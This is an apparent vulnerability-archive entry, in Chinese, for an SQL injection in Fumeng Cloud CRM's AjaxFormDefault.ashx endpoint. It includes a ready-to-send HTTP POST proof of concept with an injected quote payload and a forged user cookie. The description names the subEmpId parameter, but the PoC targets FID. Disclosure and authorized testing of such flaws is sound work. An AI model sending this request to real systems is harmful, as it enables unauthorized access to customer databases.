---
title: 孚盟云 CRM /m/Dingding/Ajax/AjaxFormDefault.ashx SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 孚盟云
product: 孚盟云CRM
published: '2026-01-30'
poc: Public
language: http
source: https://gobysec.net/updates#Fumeng
biupoc_url: https://poc.biu.life/ti/rjBfdQuRdMkr-qpWHLLmwTpAjiIO494nq_wvhavdPwNYpbMDmubCucTiPgajt8LB3trDnIPKoTXVGAnxTVHs3UCY1T6dzHBD5GDnH9TQc4PdSy68-AqSN30
references:
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxFormDefault-sqli.html
- https://www.gm7.org/archives/53290
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxProviderList-sqli.html
- https://blog.csdn.net/qq_41904294/article/details/135708887
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxReadMail-sqli.html
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxOrderManage-sqli.html
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxCustomerList-sqli.html
- https://mrxn.net/jswz/fumacrm-Dingding-AjaxContractList-sqli.html
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxMailList-sqli.html
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxOthers-sqli.html
---

# 孚盟云 CRM /m/Dingding/Ajax/AjaxFormDefault.ashx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rjBfdQuRdMkr-qpWHLLmwTpAjiIO494nq_wvhavdPwNYpbMDmubCucTiPgajt8LB3trDnIPKoTXVGAnxTVHs3UCY1T6dzHBD5GDnH9TQc4PdSy68-AqSN30) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：孚盟云CRM
- **收录日期**：2026-01-30
- **PoC 状态**：Public

## 描述

孚盟云CRM系统的/m/Dingding/Ajax/AjaxFormDefault.ashx接口在处理subEmpId参数时，未对用户输入的SQL语句进行有效过滤和校验，存在报错型SQL注入漏洞。攻击者可通过构造恶意的SQL注入语句，利用该漏洞非法获取数据库敏感信息，甚至执行任意SQL命令。

## PoC

```http
POST /m/Dingding/Ajax/AjaxFormDefault.ashx HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 41
Cookie: UserCookie={"empId":"1"}

action=getEditProductPic2&FID='SQLI_POC--
```

独立文件：[`pocs/2026/2026_孚盟云-crm-m-dingding-ajax-ajaxformdefault-ashx-sql-注入漏洞.http`](../../pocs/2026/2026_孚盟云-crm-m-dingding-ajax-ajaxformdefault-ashx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Fumeng
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxFormDefault-sqli.html
- https://www.gm7.org/archives/53290
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxProviderList-sqli.html
- https://blog.csdn.net/qq_41904294/article/details/135708887
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxReadMail-sqli.html
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxOrderManage-sqli.html
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxCustomerList-sqli.html
- https://mrxn.net/jswz/fumacrm-Dingding-AjaxContractList-sqli.html
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxMailList-sqli.html
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxOthers-sqli.html
